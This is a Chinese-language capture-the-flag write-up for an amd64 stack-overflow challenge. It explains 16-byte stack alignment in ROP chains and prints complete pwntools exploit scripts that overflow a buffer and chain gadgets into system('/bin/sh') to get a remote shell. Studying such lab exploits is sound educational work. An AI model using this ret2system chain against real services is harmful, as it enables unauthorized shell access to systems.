## 题目信息

- 架构：amd64
- 保护：No Canary，NX enabled，No PIE，Full RELRO
- 漏洞：栈溢出，ROP，自带`/bin/sh`字符串，无需 ret2libc
- IP：HOST:PORT
- Port：PORT

## 分析

1. `checksec`查看保护，无 PIE，所有地址固定；Full RELRO 仅保护 GOT 表，不影响直接调用`system@plt`。
2. 栈溢出，使用 pattern 得到**到返回地址偏移为 40 字节**。
3. x64 Linux 调用 libc 函数存在**16 字节栈对齐要求**：`call`执行瞬间，`rsp`必须是 16 的整数倍。ROP 拼接 gadget 很容易差 8 字节，缺少对齐 ret 会导致远程进程直接崩溃 RST，本地 gdb 有时容错可以跑通。
4. Gadget 收集：
   - `pop rdi; ret`：`0x40126b`，用于给`system`传第一个参数
   - 单独 ret gadget：`0x401016`，用于栈对齐
5. 字符串：`/bin/sh`地址`0x402004`

> 
> 踩坑点：
> 一开始直接写`payload = b'a'*40 + p64(pop_rdi)+p64(sh)+p64(system)`，**缺少栈对齐 ret gadget**，远程触发 SIGSEGV。
> 网上 wp 使用`offset=0x20(32)`，将 40 字节填充拆分为`b'a'*32 + p64(1)`，二者等价；`p64(1)`只是填充缓冲区后方 8 字节垃圾数据，不是必须。推荐直接使用 pattern 算出的 40 字节偏移写法，可读性更好。

## Exploit

```
from pwn import *
io = remote('HOST:PORT', 15889)
elf = ELF('./pwn')

offset = 40
pop_rdi = 0x40126b
ret = 0x401016
sh_addr = 0x402004
system_addr = elf.sym['system']

# 40字节填充覆盖到返回地址，开头插入ret完成栈对齐
payload = b'a'*offset + p64(ret) + p64(pop_rdi) + p64(sh_addr) + p64(system_addr)

io.recvuntil(b'Please Input your name.')
io.send(payload)
io.interactive()
```

## 另一种等价 wp 风格 payload（供对照）

```
offset = 0x20
payload = b'a'*offset + p64(1) + p64(ret) + p64(pop_rdi) + p64(sh_addr) + p64(system_addr)
```

## 总结

本题核心考点：栈溢出 + x64 ROP 栈对齐。
偏移 40 是 pattern 算出的到返回地址距离；32 字节只是缓冲区大小，两种填充写法等价。**远程崩溃最主要原因是没有添加单独 ret gadget 做栈对齐**，而非偏移错误。拿到 shell 后执行`cat flag`读取 flag。





# 栈对齐（x86-64 Linux 强制规则，pwn 高频坑）

> 
> 一句话：**Linux x64 要求：`call` 指令执行瞬间，`rsp`（栈指针寄存器）的值必须是 16 的整数倍（16 字节对齐）。**      #RSP永远指向栈顶（当前栈最低地址）
> 不对齐，调用 system /printf/puts 这类 libc 函数时，这些libc函数里大概率包含call指令，所以会触发栈对齐，大概率直接段错误 `SIGSEGV`。

## 先搞懂 call 和 ret 对 rsp 的影响

`call func`：

1. 把**下一条指令地址**压入栈（栈向下增长，`rsp -= 8`）
2. 跳转到 func

`ret`：

1. 从栈弹出一个地址（`rsp +=8`）
2. 跳转到这个地址

每次 call，rsp 自动 `-8`，这就是对齐的根源。

## 正常程序里是什么样？

程序刚进入一个函数时，`rsp` 天然是 16 字节对齐的。
函数内部如果有 `call`，rsp -=8 → 变成 `16n -8`。
函数执行完 `ret`，rsp +=8，恢复对齐。

## ROP 的时候为什么容易乱？

ROP 是手动拼接一串 `ret` 结尾的 gadget，**没有正常函数的栈维护逻辑**。

举你这道题例子：
我们劫持返回地址，rip 跳到 `pop_rdi; ret`

1. `pop rdi`：从栈拿 8 字节，`rsp +=8`
2. `ret`：`rsp +=8`，然后跳转

假设此时我们直接跳 `system`：
`call system` 执行瞬间，rsp 是 `16n + 8` → **不是 16 倍数，不对齐！**
system 内部会调用 libc 里的函数（比如 `io` 相关），libc 的汇编代码**硬性依赖 16 字节对齐**，一旦不满足直接崩溃。

✅ 解决办法：**插入一条单独的 `ret` gadget（只做 ret，不做别的）**
`ret` 的作用：`rsp +=8`，把 `16n+8` → `16n+16`，变成 16 倍数。
这时再 `call system`，就满足对齐规则。

> 
> 这个单独 ret，业内叫**对齐 ret**。你题目里 `ret = 0x401016` 就是干这个的。

## 套进你这道题两种等价 payload 看对齐

### 版本 A（推荐，偏移 40）

```
payload = b'a'*40 + p64(ret) + p64(pop_rdi) + p64(sh) + p64(system)
```

栈执行流程：

1. 覆盖返回地址为 `ret(0x401016)`
2. 函数 ret，rip 跳到单独 ret：`rsp +=8` → **完成对齐**
3. rip 跳到 `pop_rdi;ret`：pop rdi（rsp+8），ret（rsp+8）
4. rip 跳到 system，call system 这一刻 rsp 满足 16 字节对齐，正常执行。

### 版本 B（wp 写法，32+a + p64 (1)）

```
payload = b'a'*0x20 + p64(1) + p64(ret) + p64(pop_rdi) + p64(sh) + p64(system)
```

逻辑一模一样，只是前面填充拆分方式不同，同样靠那个单独 ret 做对齐。

## 重要误区澄清

1. ❌ 不是所有 ROP 都必须对齐：**只有调用 libc 函数（system、puts、printf）才需要**。调用程序自身 plt 里简单函数，可能碰巧不对齐也不崩。本地 gdb 有时候容错高，**本地能跑，远程直接崩，90% 就是栈对齐**。
2. ❌ 不是 rsp 必须等于 0x10、0x20 这种，**只要是 16 的整数倍就行**。
3. ✅ 判断小技巧：
看 ROP 链到`call 目标函数`之前，一共执行了多少次`pop`和`ret`，统计 rsp 增减。
嫌麻烦就：拿不准的时候，在 ROP 链最开头加一条单独 ret 做对齐。

## 极简记忆口诀

> 
> x64 Linux ROP，调用 libc 函数前，`call`那一刻 rsp 必须 16 字节对齐；
> ROP 拼接容易差 8 字节，插一条裸 ret gadget，rsp +=8，一键对齐。




怎么判断触发了栈对齐报错：本地 gdb 跑能拿到 shell，远程一打就 `Connection reset by peer`（SIGSEGV）；gadget、偏移、参数全部没错，就差 8 字节 rsp。

其他：
现象            	                                                                               大概率原因
本地 gdb 能跑，远程 RST；gadget / 偏移 / 参数全正确	        ✅ 栈对齐
本地直接 crash，rip 指向非法地址	                                                偏移写错 /gadget 地址错误
io.recvuntil 超时，报 EOFError	                                                输入输出时序问题
Could not connect                                                                   	靶机网络 / 端口失效

## 完整 exp

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2text / ROP 栈对齐（amd64）
※ 本文件根据 04_ret2text_ROP栈对齐/writeup.md 里的代码整理，未重新跑通（题目端口已归档，原题二进制没留）。

远程: HOST:PORT
保护: No Canary / NX enabled / No PIE / Full RELRO
漏洞: 栈溢出，到返回地址偏移 40 字节；程序自带 /bin/sh（0x402004），无需 ret2libc
关键点: x64 调 libc 函数（system 等）要求 call 瞬间 rsp 16 字节对齐，
        所以在 ROP 链最前面插一条单独 ret gadget 做对齐，否则远程 SIGSEGV（本地 gdb 可能误跑通）。
"""
import os
from pwn import *

context(arch='amd64', os='linux', log_level='info')
# context.log_level = 'debug'

io = remote('HOST:PORT', 15889)   # 端口已归档，比赛时改题目给的 host:port

offset    = 40            # pattern 算出的到返回地址的距离（缓冲区 0x20 + 8 字节垃圾也等价）
pop_rdi   = 0x40126b      # pop rdi ; ret
ret       = 0x401016      # 单独 ret，用于 16 字节栈对齐
sh_addr   = 0x402004      # 程序内 "/bin/sh" 字符串

# 有原题二进制时从 ELF 里取 system@plt（writeup 原写法）
if os.path.exists('./pwn'):
    elf = ELF('./pwn')
    system_addr = elf.sym['system']
else:
    system_addr = 0   # ← 没原题文件时手动填 system@plt 的地址

payload = b'a' * offset + p64(ret) + p64(pop_rdi) + p64(sh_addr) + p64(system_addr)

io.recvuntil(b'Please Input your name.')
io.send(payload)
io.interactive()

# ── 小抄：中文提示必须 .encode() ──────────────────────────────
# b'请选择操作：'         ❌ SyntaxError：bytes 字面量只允许 ASCII
# '请选择操作：'.encode()  ✅ 先 str 再编码成 bytes（默认 utf-8）
```
